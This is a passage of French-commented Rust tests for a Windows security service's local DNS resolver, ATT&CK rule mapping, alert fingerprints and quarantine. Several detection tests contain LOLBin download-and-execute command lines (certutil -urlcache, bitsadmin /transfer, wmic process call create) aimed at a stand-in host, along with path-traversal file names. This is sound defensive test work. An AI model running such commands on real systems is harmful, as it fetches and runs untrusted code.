    let r = requete_lue(&requete_dns(9, "Pub.Test", 1));
    assert!(matches!(traiter(&r, true, &bloque), Action::Repondre(_)));
    assert_eq!(traiter(&r, false, &bloque), Action::Relayer);
    assert_eq!(traiter(&requete_lue(&requete_dns(9, "ok.test", 1)), true, &bloque), Action::Relayer);
}

/// Dégradation ouverte : 30 s sans aucune réponse d'amont (requêtes relayées) → arrêt ; une réponse remet à zéro
#[test]
fn degradation_ouverte_amont_muet() {
    let mut s = crate::dns_local::Sante::default();
    assert!(!s.noter(false, 100));
    assert!(!s.noter(false, 129));
    assert!(s.noter(false, 130), "30 s de silence");
    assert!(!s.noter(true, 131));
    assert!(!s.noter(false, 140));
    assert!(!s.noter(false, 169));
    assert!(s.noter(false, 170));
}

/// Port source du relais : toujours dans la plage dynamique, toute la plage couverte (relecture de #161, constat 1)
#[test]
fn dns_port_source_dynamique() {
    use crate::dns_local::port_dynamique;
    assert_eq!(port_dynamique(0), 49152);
    assert_eq!(port_dynamique(16383), 65535);
    assert_eq!(port_dynamique(16384), 49152);
    assert_eq!(port_dynamique(u16::MAX), 65535);
    assert!((0..=u16::MAX).all(|a| port_dynamique(a) >= 49152));
}

/// Amonts : serveurs des cartes physiques, sans boucle locale, sans doublon, IPv4 d'abord, 4 au plus ; carte
/// virtuelle écartée
#[test]
fn dns_amonts_des_cartes_physiques() {
    use crate::dns_surveillance::CarteDns;
    let carte = |t: u32, dns: &[&str]| CarteDns { id: "{A}".into(), nom: "n".into(), type_carte: t, dns: dns.iter().map(|s| s.to_string()).collect(), materielle: true, ..Default::default() };
    let l = crate::dns_local::amonts(&[
        carte(6, &["192.0.2.53", "127.0.0.1", "::1", "192.0.2.53", "fe80::1%12"]),
        carte(131, &["198.51.100.1"]),
        carte(71, &["2001:db8::53", "198.51.100.2", "198.51.100.3"]),
    ]);
    let attendu: Vec<std::net::IpAddr> = ["192.0.2.53", "198.51.100.2", "198.51.100.3", "2001:db8::53"].iter().map(|s| s.parse().unwrap()).collect();
    assert_eq!(l, attendu);
}

/// Constat C-10 (audit du 2026-11-23) : générateur aléatoire en échec → aucun identifiant ni port, rien n'est relayé
/// (échec fermé, comme `api::jeton_depuis_alea`) ; jamais des valeurs nulles
#[test]
fn dns_alea_echec_ferme() {
    use crate::dns_local::alea_u16;
    assert_eq!(alea_u16(false, [0, 0]), None);
    assert_eq!(alea_u16(false, [0x12, 0x34]), None);
    assert_eq!(alea_u16(true, [0x12, 0x34]), Some(u16::from_ne_bytes([0x12, 0x34])));
    assert_eq!(alea_u16(true, [0, 0]), Some(0), "un tirage nul reste un tirage");
    let s = include_str!("dns_local.rs");
    let f = &s[s.find("fn identifiant_aleatoire() -> Option<u16>").expect("identifiant optionnel")..];
    assert!(f[..f.find("\n}").unwrap()].contains(".is_ok()"), "statut du générateur lu");
    for appel in ["lier_amont(identifiant_aleatoire,", "(socket_amont(amont), identifiant_aleatoire()) else { return Err(Bilan::EchecLocal) }",
        "let id = identifiant_aleatoire()?;", "let Some(id) = identifiant_aleatoire() else { return false };", "let Some(id) = identifiant_aleatoire() else { return Bilan::EchecLocal };"] {
        assert!(s.contains(appel), "{appel}");
    }
}

/// Constat C-6 (audit du 2026-11-23) : relais TCP vers un amont borné par une échéance totale ; un amont qui goutte un
/// octet à la fois (sous le délai par lecture) ne tient plus sa place au-delà
#[test]
fn dns_relais_tcp_echeance_totale() {
    use std::io::{Read, Write};
    let l = std::net::TcpListener::bind("127.0.0.1:0").unwrap();
    let cible = l.local_addr().unwrap();
    std::thread::spawn(move || {
        if let Ok((mut c, _)) = l.accept() {
            let mut t = [0u8; 512];
            let _ = c.read(&mut t);
            // Longueur annoncée 200, puis un octet toutes les 300 ms : 60 s sans échéance totale
            for o in [0u8, 200].into_iter().chain(std::iter::repeat(0u8)) {
                if c.write_all(&[o]).is_err() {
                    return;
                }
                std::thread::sleep(std::time::Duration::from_millis(300));
            }
        }
    });
    let p = requete_dns(5, "lent.test", 1);
    let r = requete_lue(&p);
    let debut = std::time::Instant::now();
    assert_eq!(crate::dns_local::relayer_tcp_vers(&p, &r.question, cible, crate::dns_local::ECHEANCE_TCP_AMONT), None);
    let duree = debut.elapsed();
    assert!(duree < crate::dns_local::ECHEANCE_TCP_AMONT + std::time::Duration::from_secs(2), "échéance totale tenue : {duree:?}");
}

/// Constat C-7 (audit du 2026-11-23) : 30 s d'échecs sur les seules requêtes des clients ne déclarent pas le silence ;
/// il faut que la sonde du service échoue aussi. Sonde répondue : fenêtre remise à zéro
#[test]
fn dns_silence_confirme_par_la_sonde() {
    let mut s = crate::dns_local::Sante::default();
    assert!(!s.noter(false, 100));
    assert!(s.noter(false, 130), "seuil atteint");
    assert!(!s.confirmer(true), "sonde répondue : pas de silence");
    assert!(!s.noter(false, 131), "fenêtre remise à zéro");
    assert!(!s.noter(false, 160));
    assert!(s.noter(false, 161));
    assert!(s.confirmer(false), "sonde muette aussi : silence");
    let src = include_str!("dns_local.rs");
    let r = &src[src.find("fn repondre(").unwrap()..];
    let r = &r[..r.find("fn prendre(").unwrap()];
    let confirmer = ".confirmer(s == Bilan::Reponse)";
    assert!(r.find("sonder_bilan(&amonts)").unwrap() < r.find(confirmer).unwrap());
    assert!(r.find(confirmer).unwrap() < r.find("f();").unwrap(), "cartes rendues seulement après la sonde");
    assert!(r.find(confirmer).unwrap() < r.find("self.arret.store(true").unwrap(), "essai arrêté seulement après la sonde");
}

/// Audit de #281, S281-01 : un relais impossible depuis le poste (ports de la plage dynamique occupés par un compte
/// standard, générateur en échec) n'est ni une réponse ni un silence de l'amont ; dernier recours : le port 0, choisi
/// par Windows
#[test]
fn dns_echec_local_pas_un_silence() {
    use crate::dns_local::{bilan, lier_amont, Bilan};
    assert_eq!(bilan(&[Bilan::EchecLocal, Bilan::EchecLocal]), Bilan::EchecLocal);
    assert_eq!(bilan(&[Bilan::EchecLocal, Bilan::Muet]), Bilan::Muet);
    assert_eq!(bilan(&[Bilan::Muet, Bilan::Reponse]), Bilan::Reponse);
    assert_eq!(bilan(&[]), Bilan::EchecLocal);
    // Plage dynamique occupée : 8 tirages refusés, puis le port 0
    let mut essais = Vec::new();
    let mut n = 0u16;
    let r = lier_amont(|| { n += 1; Some(n) }, |p| { essais.push(p); (p == 0).then_some("socket") });
    assert_eq!(r, Some("socket"));
    assert_eq!(essais.len(), 9);
    assert!(essais[..8].iter().all(|&p| p >= 49152) && essais[8] == 0);
    let mut essais = Vec::new();
    assert_eq!(lier_amont(|| None, |p| { essais.push(p); Some(p) }), Some(0), "générateur en échec : port choisi par Windows");
    assert_eq!(essais, vec![0]);
    assert_eq!(lier_amont(|| Some(5), |p| Some(p)), Some(crate::dns_local::port_dynamique(5)), "premier tirage libre : gardé");
    let src = include_str!("dns_local.rs");
    let r = &src[src.find("fn repondre(").unwrap()..];
    let r = &r[..r.find("fn noter_echec_local(").unwrap()];
    let local = &r[r.find("if b == Bilan::EchecLocal {").expect("échec local à part")..];
    let local = &local[..local.find("} else {").unwrap()];
    assert!(local.contains("noter_echec_local()") && !local.contains(".noter("), "échec local jamais noté comme amont muet");
    let sonde = &r[r.find("if s == Bilan::EchecLocal {").expect("sonde en échec local")..];
    assert!(sonde[..sonde.find("} else {").unwrap()].contains("false"), "sonde en échec local : pas de silence");
}

/// Échec instable du scénario d'intégration « Filtrage activé (7.4) » (run 45365657788 : écoute sur ::1 et 127.0.0.1
/// port 53 encore vue 10 s après « filtrage off », un curl du service tué à l'arrêt suivant). Cause : les sockets du
/// résolveur, créés par `socket()` de Winsock, étaient héritables ; tout programme lancé par le service pendant que le
/// résolveur tournait (curl d'un téléchargement : jusqu'à 180 s) en recevait une copie et gardait le port lié après leur
/// fermeture par le service. Sockets non héritables ; un port fermé par le service pendant qu'un enfant vit est libre
#[test]
fn dns_sockets_du_resolveur_non_heritables() {
    use std::os::windows::io::FromRawSocket;
    use std::os::windows::process::CommandExt;
    use windows::Win32::Foundation::{GetHandleInformation, HANDLE, HANDLE_FLAG_INHERIT};
    // Comportement : un enfant lancé pendant que le socket est ouvert ne retient pas le port après sa fermeture
    let u = unsafe { std::net::UdpSocket::from_raw_socket(crate::dns_local::lier_exclusif("127.0.0.1:0".parse().unwrap(), false).expect("liaison")) };
    let port = u.local_addr().unwrap().port();
    let mut enfant = std::process::Command::new(crate::natif::systeme32("cmd.exe"))
        .args(["/d", "/c", "ping -n 8 127.0.0.1 >nul"])
        .creation_flags(0x0800_0000)
        .spawn()
        .expect("enfant lancé");
    drop(u);
    let relie = crate::dns_local::lier_exclusif(std::net::SocketAddr::from(([127, 0, 0, 1], port)), false);
    let _ = enfant.kill();
    let _ = enfant.wait();
    if let Ok(s) = &relie {
        unsafe { drop(std::net::UdpSocket::from_raw_socket(*s)) };
    }
    assert!(relie.is_ok(), "port {port} encore tenu par l'enfant après sa fermeture par le service : {relie:?}");
    for adresse in ["127.0.0.1:0", "[::1]:0"] {
        for tcp in [false, true] {
            let brut = crate::dns_local::lier_exclusif(adresse.parse().unwrap(), tcp).expect("liaison");
            let mut drapeaux = 0u32;
            let lu = unsafe { GetHandleInformation(HANDLE(brut as *mut core::ffi::c_void), &mut drapeaux) };
            unsafe { drop(std::net::UdpSocket::from_raw_socket(brut)) };
            assert!(lu.is_ok(), "drapeaux du socket illisibles ({adresse}, tcp : {tcp}) : {lu:?}");
            assert_eq!(drapeaux & HANDLE_FLAG_INHERIT.0, 0, "socket héritable par les programmes lancés par le service ({adresse}, tcp : {tcp})");
        }
    }
}

/// Parseur et réponses : aucune panique, quelle que soit l'entrée
#[test]
fn dns_torturer() {
    let bonne = requete_dns(1, "a.pub.test", 1);
    torturer(&bonne, &mut |p| {
        for max in [crate::dns_local::MAX_UDP, crate::dns_local::MAX_TCP] {
            if let crate::dns_local::Lecture::Requete(r) = crate::dns_local::lire_requete(p, max) {
                let _ = crate::dns_local::reponse_bloquee(&r);
                let _ = crate::dns_local::reponse_nxdomain(&r);
                let _ = crate::dns_local::traiter(&r, true, &|_: &str| true);
                let _ = crate::dns_local::reponse_assortie(p, r.id, &r.question.brute);
            }
        }
        let _ = crate::dns_local::reponse_assortie(p, 1, &bonne[12..]);
        let _ = crate::dns_local::avec_id(p, 2);
    });
}

/// MITRE : une destination de Microsoft n'est pas une capture audio ; l'usage du micro (VIE-001) l'est toujours
#[test]
fn mitre_micro_pas_microsoft() {
    use crate::commun::Alerte;
    let mut a = Alerte { regle: "RES-003".into(), raisons: "première connexion à Internet de ce programme (lancé par services)".into(),
        destination: "mobile.events.data.microsoft.com".into(), ..Default::default() };
    crate::mitre::enrichir(&mut a);
    assert!(!a.mitre.contains("T1123"), "{}", a.mitre);
    // VIE-001 : la technique est posée par le code qui produit l'alerte (surveillances.rs), plus par les mots du texte
    let mut v = Alerte { regle: "VIE-001".into(), raisons: "Zoom utilise le micro pour la première fois".into(), destination: "Micro".into(), mitre: "T1123".into(), ..Default::default() };
    crate::mitre::enrichir(&mut v);
    assert_eq!(v.mitre, "T1123 Capture audio");
    let mut c = Alerte { regle: "VIE-001".into(), raisons: "Zoom utilise la caméra pour la première fois".into(), destination: "Caméra".into(), mitre: "T1125".into(), ..Default::default() };
    crate::mitre::enrichir(&mut c);
    assert_eq!(c.mitre, "T1125 Capture vidéo");
}

// ------------------------------------------------------------ couverture ATT&CK, lot 2 : la technique vient de la règle

/// Chaque règle du registre a sa technique dans la table (liste fixe, posée par l'alerte, ou « aucune » dite) ; chaque
/// identifiant a une forme ATT&CK et un nom ; seules les règles à plusieurs comportements laissent leur code la poser
#[test]
fn attack_lot2_table_des_techniques_complete() {
    use crate::regles::{Techniques, REGLES};
    let mut par_l_alerte = Vec::new();
    for r in REGLES {
        match r.techniques {
            Techniques::Fixes(t) => {
                assert!(!t.is_empty(), "{} : liste fixe vide (écrire Aucune)", r.id);
                for id in t {
                    assert_eq!(crate::mitre::identifiants_du_texte(id), vec![id.to_string()], "{} : identifiant mal formé {id}", r.id);
                    assert_ne!(crate::mitre::libelle(id), *id, "{} : technique {id} sans nom dans mitre::NOMS", r.id);
                    // ATT&CK v20 : ces identifiants ont été déplacés (docs/validation/carte-attack.md)
                    assert!(!["T1562.001", "T1562.002", "T1562.004", "T1070.001", "T1176"].contains(id), "{} : identifiant d'avant v20 {id}", r.id);
                }
            }
            Techniques::ParLAlerte => par_l_alerte.push(r.id),
            Techniques::Aucune => {}
        }
    }
    par_l_alerte.sort();
    assert_eq!(par_l_alerte, ["CHA-001", "COR-R7", "EXP-DPI-001", "EXP-IDS-001", "EXP-NDR-001", "PER-001", "PER-002", "PRC-002", "PRC-003", "VIE-001", "VIE-002"]);
    // Toute technique posée par le code (identifiants littéraux) a un nom
    for (nom, source) in [("dpi", include_str!("dpi.rs")), ("ndr", include_str!("ndr.rs")), ("siem", include_str!("siem.rs")),
                          ("processus", include_str!("processus.rs")), ("persistance", include_str!("persistance.rs")),
                          ("parefeu", include_str!("parefeu.rs")), ("surveillances", include_str!("surveillances.rs"))] {
        for id in regex::Regex::new(r#""(T1[0-9]{3}(?:\.[0-9]{3})?)""#).unwrap().captures_iter(source) {
            assert_ne!(crate::mitre::libelle(&id[1]), &id[1], "{nom} : technique {} sans nom", &id[1]);
        }
    }
}

/// Plus aucune recherche de mots pour la technique : le texte de l'alerte ne la change pas, la règle si
#[test]
fn attack_lot2_technique_par_regle_et_non_par_mots() {
    use crate::commun::Alerte;
    let m = include_str!("mitre.rs");
    let conseils = &m[m.find("const CONSEILS").expect("table des conseils")..];
    assert!(!regex::Regex::new(r#""T1[0-9]{3}"#).unwrap().is_match(conseils), "technique restée dans la table des mots-clés");
    // « leurre » dans le texte d'une règle de santé : aucune technique (avant : T1486 par le mot)
    let mut a = Alerte { regle: "SAN-001".into(), raisons: "collecte Leurres indisponible : leurre non posé".into(), ..Default::default() };
    crate::mitre::enrichir(&mut a);
    assert_eq!(a.mitre, "");
    // LEU-001 sans le mot « leurre » : T1486 quand même
    let mut b = Alerte { regle: "LEU-001".into(), raisons: "fichier modifié".into(), ..Default::default() };
    crate::mitre::enrichir(&mut b);
    assert_eq!(b.mitre, "T1486 Chiffrement de données (rançongiciel)");
    // Plusieurs techniques : libellés séparés par « / » ; règle posée par l'alerte : identifiants du code
    let mut c = Alerte { regle: "PRC-002".into(), mitre: "T1059.001 / T1027".into(), ..Default::default() };
    crate::mitre::enrichir(&mut c);
    assert_eq!(c.mitre, "T1059.001 PowerShell / T1027 Code obscurci");
    let mut d = Alerte { regle: "EXP-NDR-001".into(), mitre: "T1557.002".into(), raisons: "usurpation ARP  [MITRE T1557.002]".into(), ..Default::default() };
    crate::mitre::enrichir(&mut d);
    assert_eq!(d.mitre, "T1557.002 Usurpation ARP");
    // Corrélation : la technique de l'incident vient de la table (COR-R4 : T1685.005, ancien T1070.001)
    assert_eq!(crate::mitre::identifiants_de_regle("COR-R4", "T1070.001"), ["T1685.005"]);
    assert_eq!(crate::mitre::identifiants_de_regle("COR-R7", "T1685.001"), ["T1685.001"], "COR-R7 : technique de l'événement");
}

/// Empreinte des exceptions : la règle et le code de comportement posé par le producteur, jamais le libellé
/// Prérelecture de #246, D1 ; audit, S246-01 : deux RES-002 du même programme vers la même destination, l'une « non
/// signé », l'autre « balise », restent deux comportements : une exception ou un apprentissage sur la première ne tait
/// pas la seconde ; deux alertes IDS de règles différentes non plus (S246-04)
#[test]
fn attack_lot2_empreinte_pas_plus_grossiere() {
    use crate::apprentissage::signature_avec;
    use crate::commun::Alerte;
    let base = Alerte { regle: "RES-002".into(), chemin: r"C:\x\a.exe".into(), destination: "203.0.113.5".into(), mitre: "T1071.001 / T1041 / T1105".into(), ..Default::default() };
    let non_signe = Alerte { raisons: "connexion suspecte : non signé".into(), comportement: "non-signe".into(), ..base.clone() };
    let balise = Alerte { raisons: "connexion suspecte : non signé, balise (connexions régulières)".into(), comportement: "balise+non-signe".into(), ..base.clone() };
    assert_ne!(signature_avec(&non_signe, "e"), signature_avec(&balise, "e"));
    let ids1 = Alerte { regle: "EXP-IDS-001".into(), raisons: "IDS sid 9000014 : Scanner Nmap".into(), comportement: "sid:9000014".into(), ..Default::default() };
    let ids2 = Alerte { regle: "EXP-IDS-001".into(), raisons: "IDS sid 9000015 : Scanner Nikto".into(), comportement: "sid:9000015".into(), ..Default::default() };
    assert_ne!(signature_avec(&ids1, "e"), signature_avec(&ids2, "e"));
    // VIE-002 : ngrok porte T1572, un autre outil T1219
    let mut v = Alerte { regle: "VIE-002".into(), mitre: "T1572".into(), ..Default::default() };
    crate::mitre::enrichir(&mut v);
    assert_eq!(v.mitre, "T1572 Tunnel de protocole");
}

/// Revue de l'auditeur du 2026-11-22, point 2 : l'empreinte ne dépend ni des techniques ATT&CK ni des conseils ;
/// changer une technique, un conseil ou le texte des raisons d'une alerte qui porte un code ne change aucune empreinte
#[test]
fn audit_p2_empreinte_independante_des_techniques_et_conseils() {
    use crate::apprentissage::signature_avec;
    use crate::commun::Alerte;
    let a = Alerte { regle: "PRC-003".into(), chemin: r"C:\Windows\System32\certutil.exe".into(),
        comportement: "PRC-003:certutil".into(), mitre: "T1105 / T1047".into(), conseil: "Vérifiez la commande.".into(),
        raisons: "outil détourné : certutil -urlcache".into(), ..Default::default() };
    let s = signature_avec(&a, "Microsoft");
    for b in [
        Alerte { mitre: "T1105".into(), ..a.clone() },
        Alerte { mitre: "T1105 Transfert d'outils / T1218 Exécution par binaire signé".into(), ..a.clone() },
        Alerte { mitre: String::new(), ..a.clone() },
        Alerte { conseil: "Autre conseil, réécrit.".into(), ..a.clone() },
        Alerte { raisons: "LOLBin : certutil (texte retouché)".into(), ..a.clone() },
    ] {
        assert_eq!(signature_avec(&b, "Microsoft"), s, "empreinte changée par technique, conseil ou texte");
    }
    // Un autre outil vu, ou une autre règle : une autre empreinte
    assert_ne!(signature_avec(&Alerte { comportement: "PRC-003:bitsadmin".into(), ..a.clone() }, "Microsoft"), s);
    assert_ne!(signature_avec(&Alerte { regle: "PRC-002".into(), ..a.clone() }, "Microsoft"), s);
    // Garde statique : le calcul de l'empreinte ne lit ni le module des techniques ni les conseils
    let src = include_str!("apprentissage.rs");
    let d = src.find("pub fn signature_avec").expect("signature_avec");
    let fin = src[d..].find("\n}").expect("fin de signature_avec");
    let corps = &src[d..d + fin];
    let code: String = corps.lines().filter(|l| !l.trim_start().starts_with("//")).collect();
    for interdit in ["mitre", "conseil"] {
        assert!(!code.contains(interdit), "signature_avec lit « {interdit} »");
    }
}

/// Revue de l'auditeur du 2026-11-22, point 2 : migration d'un format d'empreinte précédent, jamais un silence
#[test]
fn audit_p2_migration_comptee() {
    use crate::apprentissage::{migrer, Etat, Exception};
    let mut e = Etat { format: 2, ..Default::default() };
    e.exceptions.push(Exception { signature: "sha256:ancienne".into(), description: "a.exe".into(), date: "2026-11-01".into() });
    e.exceptions.push(Exception { signature: "sha256:autre".into(), description: "b.exe".into(), date: "2026-11-02".into() });
    for x in ["sha256:x", "sha256:y", "sha256:z"] {
        e.appris.insert(x.into());
    }
    assert!(migrer(&mut e));
    assert!(e.exceptions.is_empty() && e.appris.is_empty(), "rien d'ancien ne s'applique");
    assert_eq!(e.exceptions_perimees.len(), 2, "exceptions gardées (description, date)");
    assert_eq!(e.exceptions_perimees[0].description, "a.exe");
    assert_eq!(e.appris_perimes, 3);
    // Déjà au format : rien ne bouge
    assert!(!migrer(&mut e));
    assert_eq!((e.exceptions_perimees.len(), e.appris_perimes), (2, 3));
    // Le nombre est publié dans l'état pour la page Santé
    let m = include_str!("moniteur.rs");
    assert!(m.contains("exceptions_perimees: crate::apprentissage::perimes().0"));
}

/// Audit de #255, S255-05 et S255-06 : une copie de côté n'écrase jamais une copie existante
#[test]
fn audit_p2_copie_de_cote_jamais_ecrasee() {
    use crate::apprentissage::nom_libre;
    assert_eq!(nom_libre("apprentissage-illisible", "20261122101500", |_| false), "apprentissage-illisible-20261122101500.json");
    let pris = ["apprentissage-format2-1.json", "apprentissage-format2-1-2.json"];
    assert_eq!(nom_libre("apprentissage-format2", "1", |n| pris.contains(&n)), "apprentissage-format2-1-3.json");
    // Le démarrage ne réécrit pas un fichier qu'il n'a pas pu lire, et ne renomme que sur une erreur de format
    let src = include_str!("apprentissage.rs");
    assert!(src.contains("None if chemin.exists() => {\n                ecrire_au_demarrage = false;") || src.contains("None if chemin.exists() => {\r\n                ecrire_au_demarrage = false;"));
    assert!(src.contains("if ecrire_au_demarrage {"));
    assert!(!src.contains("\"apprentissage-illisible.json\""), "nom fixe");
    // S255-07 : tant que le fichier n'a pas été chargé, aucune écriture ne le remplace (une seule écriture hors démarrage)
    assert_eq!(src.matches("commun::ecrire(FICHIER").count(), 2, "écritures hors de enregistrer()");
    assert!(src.contains("if NON_CHARGE.load("));
}

/// Suivi de #255 et #258 : renommage en échec bloque les écritures ; réponse d'une exception en mémoire seulement ;
/// code de comportement de PRC-003 qui nomme chaque outil vu
#[test]
fn suivi_255_258_remarques() {
    let src = include_str!("apprentissage.rs");
    let i = src.find("ecrire_au_demarrage = r.is_ok();").expect("renommage");
    assert!(src[i..i + 400].contains("NON_CHARGE.store(true"), "renommage en échec sans blocage des écritures");
    use crate::apprentissage::reponse_exception;
    assert_eq!(reponse_exception("a.exe", false), "a.exe");
    assert!(reponse_exception("a.exe", true).contains("perdue au redémarrage"));
    assert!(include_str!("moniteur.rs").contains("apprentissage_non_charge: crate::apprentissage::non_charge()"));
    use crate::processus::code_comportement;
    use crate::regles::PRC_003;
    let deux = "cmd /c certutil -urlcache -f http://x/a.exe a.exe & wmic process call create a.exe";
    assert_eq!(code_comportement(false, &[PRC_003], deux), "PRC-003:certutil,wmic");
    assert_ne!(code_comportement(false, &[PRC_003], deux), code_comportement(false, &[PRC_003], "certutil -urlcache -f http://x/a.exe a.exe"));
}

/// Revue de l'auditeur du 2026-11-22, point 2 : codes de comportement posés par les producteurs
#[test]
fn audit_p2_codes_producteurs() {
    use crate::processus::{code_comportement, outils_lolbin};
    use crate::regles::{PRC_001, PRC_003};
    assert_eq!(outils_lolbin("CertUtil.exe -urlcache -f http://x/y"), ["certutil"]);
    assert!(outils_lolbin("notepad.exe").is_empty());
    assert_eq!(code_comportement(false, &[PRC_003], r"bitsadmin /transfer j http://x c:\y"), "PRC-003:bitsadmin");
    assert_eq!(code_comportement(true, &[PRC_003, PRC_001, PRC_003], "certutil -decode a b"), format!("document+{PRC_001}+PRC-003:certutil"));
    use crate::persistance::type_entree;
    for (c, t) in [("Run (machine)", "run"), ("RunOnce (machine, 32 bits)", "run"), ("Tâche planifiée", "tache"), ("Service", "service"),
                   ("Pilote", "pilote"), ("WMI", "wmi"), ("Dossier Démarrage", "dossier-demarrage"), ("Winlogon (u)", "winlogon"),
                   ("IFEO", "ifeo"), ("AppInit", "appinit"), ("Inconnue", "autre")] {
        assert_eq!(type_entree(c), t, "{c}");
    }
    use crate::moniteur::{codes_flux, IndicesFlux};
    let base = IndicesFlux { menace: None, non_signe: true, dossier_temporaire: false, origine: None, suspicion_ligne: None,
        nom_dns_connu: true, navigateur_doh: false, application_ip_directe: false, dns_lu: true, preexistant: false, balise: None,
        port: 443, telemetrie: false, bloque: false };
    assert_eq!(codes_flux(&base), "non-signe");
    assert_eq!(codes_flux(&IndicesFlux { balise: Some(60), ..base }), "balise+non-signe");
    assert_eq!(codes_flux(&IndicesFlux { nom_dns_connu: false, port: 4444, ..base }), "ip-directe+non-signe+port-inhabituel");
    // Pire cas : le code est borné et ASCII
    let mut a = crate::commun::Alerte { comportement: format!("é{}", "x".repeat(500)), ..Default::default() };
    crate::commun::borner_alerte(&mut a);
    assert!(a.comportement.is_ascii() && a.comportement.len() == 120);
}

#[test]
fn attack_lot2_empreinte_sur_les_identifiants() {
    use crate::apprentissage::signature_avec;
    use crate::commun::Alerte;
    let a = Alerte { regle: "PRC-002".into(), chemin: r"C:\x\p.exe".into(), mitre: "T1059.001 PowerShell / T1027 Code obscurci".into(), ..Default::default() };
    let b = Alerte { mitre: "T1059.001 PowerShell (renamed) / T1027 Obfuscated".into(), ..a.clone() };
    assert_eq!(signature_avec(&a, "e"), signature_avec(&b, "e"));
    let c = Alerte { regle: "PRC-003".into(), ..a.clone() };
    assert_ne!(signature_avec(&a, "e"), signature_avec(&c, "e"), "autre règle, autre comportement");
}

/// Couverture ATT&CK, lot 3 : la ligne « ATT&CK » de chaque fiche de docs/detection/regles.md (sous le titre, ou
/// dernière colonne d'un tableau) concorde avec la table du code ; la documentation ne peut plus diverger
#[test]
fn attack_lot3_fiches_et_table_concordent() {
    use crate::mitre::{identifiants_du_texte, libelle};
    use crate::regles::{Techniques, REGLES};
    let doc = include_str!("../../docs/detection/regles.md");
    for r in REGLES {
        let ligne = if let Some(i) = doc.find(&format!("
### {} : ", r.id)) {
            let l = doc[i + 1..].lines().nth(1).unwrap_or("");
            assert!(l.starts_with("- **ATT&CK** : "), "{} : ligne ATT&CK absente sous le titre ({l})", r.id);
            l["- **ATT&CK** : ".len()..].to_string()
        } else {
            let l = doc.lines().find(|l| l.starts_with(&format!("| {} |", r.id))).unwrap_or_else(|| panic!("{} : fiche absente", r.id));
            l.trim_end().trim_end_matches('|').rsplit('|').next().unwrap_or("").trim().to_string()
        };
        match r.techniques {
            Techniques::Fixes(t) => assert_eq!(identifiants_du_texte(&ligne), t.iter().map(|s| s.to_string()).collect::<Vec<_>>(), "{} : fiche et table divergent", r.id),
            Techniques::ParLAlerte => {
                assert!(ligne.starts_with("posée par l'alerte"), "{} : « posée par l'alerte » attendu ({ligne})", r.id);
                for id in identifiants_du_texte(&ligne) {
                    assert_ne!(libelle(&id), id, "{} : technique {id} de la fiche sans nom", r.id);
                }
            }
            Techniques::Aucune => assert!(ligne.starts_with("aucune"), "{} : « aucune » attendu ({ligne})", r.id),
        }
    }
}

/// Une chaîne PowerShell puis un outil Windows détourné ne reçoit plus T1204 par défaut : elle porte les techniques de
/// ses signaux
#[test]
fn attack_lot2_chaine_porte_les_techniques_de_ses_signaux() {
    use crate::natif::InfoListe;
    let mut arbre = crate::chaines::Arbre::default();
    arbre.fixer_pid_service(crate::tests_detection::PID_SERVICE_ESSAI);
    let liste: std::collections::HashMap<u32, InfoListe> = [(100, ("explorer", 4)), (200, ("powershell", 100)), (300, ("cmd", 200))]
        .into_iter().map(|(pid, (nom, parent))| (pid, InfoListe { nom: nom.into(), parent })).collect();
    arbre.maj(&liste);
    arbre.signaler_avec(200, 5, "PowerShell obscurci ou qui télécharge du code", &crate::mitre::identifiants_de_regle("PRC-002", "T1059.001 / T1027"));
    arbre.signaler_avec(300, 7, "détournement d'outil Windows (LOLBin)", &["T1218".to_string()]);
    let mut a = arbre.alertes(&arbre.chaines());
    assert_eq!(a.len(), 1);
    assert_eq!(a[0].mitre, "T1059.001 / T1027 / T1218");
    crate::mitre::enrichir(&mut a[0]);
    assert!(!a[0].mitre.contains("T1204"), "{}", a[0].mitre);
    assert_eq!(a[0].mitre, "T1059.001 PowerShell / T1027 Code obscurci / T1218 Binaire système détourné");
    // Signaux sans technique : la chaîne n'en invente pas
    let mut b = crate::chaines::Arbre::default();
    b.fixer_pid_service(crate::tests_detection::PID_SERVICE_ESSAI);
    b.maj(&liste);
    b.signaler(200, 6, "indice");
    b.signaler(300, 6, "autre indice");
    let mut c = b.alertes(&b.chaines());
    crate::mitre::enrichir(&mut c[0]);
    assert_eq!(c[0].mitre, "");
}

// ------------------------------------------------------------ audit du 2026-11-14, lot 1 (frontière du dossier de données)

/// B3 : un nom de copie qui sort du dossier de quarantaine (séparateur, « .. », chemin absolu, lecteur) est refusé
#[test]
fn audit_b3_nom_de_copie_simple() {
    use crate::reponse::nom_copie_simple as simple;
    for ok in ["abc-123.quarantaine", "a1b2_c3-d4-e5.quarantaine", "x"] {
        assert!(simple(ok), "{ok}");
    }
    let long = "a".repeat(201);
    for refuse in ["", "..\\victime.txt", "../victime.txt", "a/b", "a\\b", "C:\\Windows\\win.ini", "C:x", ".cache", "a..b",
                   "nom avec espace", "nom\u{0}nul", long.as_str()] {
        assert!(!simple(refuse), "{refuse:?}");
    }
    // S173-01 : identifiant non simple, même avec un nom enregistré simple : aucune action (la migration en bâtit un nom)
    use crate::reponse::ElementQuarantaine;
    let e = ElementQuarantaine { id: "..\\sortie".into(), fichier: "a.quarantaine".into(), ..Default::default() };
    assert_eq!(e.nom_fichier(), None);
    let e = ElementQuarantaine { id: "abc-123".into(), fichier: "abc-123-def.quarantaine".into(), ..Default::default() };
    assert_eq!(e.nom_fichier().as_deref(), Some("abc-123-def.quarantaine"));
}

/// B3 : à la reprise, une entrée forgée dont le nom de copie désigne un fichier hors du dossier ne fait rien
/// supprimer (avant le correctif : « en_cours », original intact, « copie » présente = le fichier visé, supprimé)
#[test]
fn audit_b3_reprise_entree_forgee_ne_supprime_rien() {
    use crate::reponse::{reprendre_quarantaine, ElementQuarantaine};
    let d = std::env::temp_dir().join(format!("der4tizer-audit-b3-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    let dq = d.join("quarantaine");
    std::fs::create_dir_all(&dq).unwrap();
    let original = d.join("original.txt");
    std::fs::write(&original, b"contenu").unwrap();
    let victime = d.join("victime.txt");
    std::fs::write(&victime, b"a garder").unwrap();
    let sha = crate::hygiene::empreinte_fichier(&original).expect("empreinte");
    for fichier in [victime.to_string_lossy().to_string(), "..\\victime.txt".to_string()] {
        let mut liste = vec![ElementQuarantaine { id: "abc".into(), chemin_origine: original.to_string_lossy().into(), fichier: fichier.clone(),
                                                  sha256: sha.clone(), etat: "en_cours".into(), ..Default::default() }];
        let messages = reprendre_quarantaine(&dq, &mut liste);
        assert!(victime.exists(), "fichier visé supprimé par {fichier}");
        assert_eq!(liste.len(), 1, "entrée conservée");
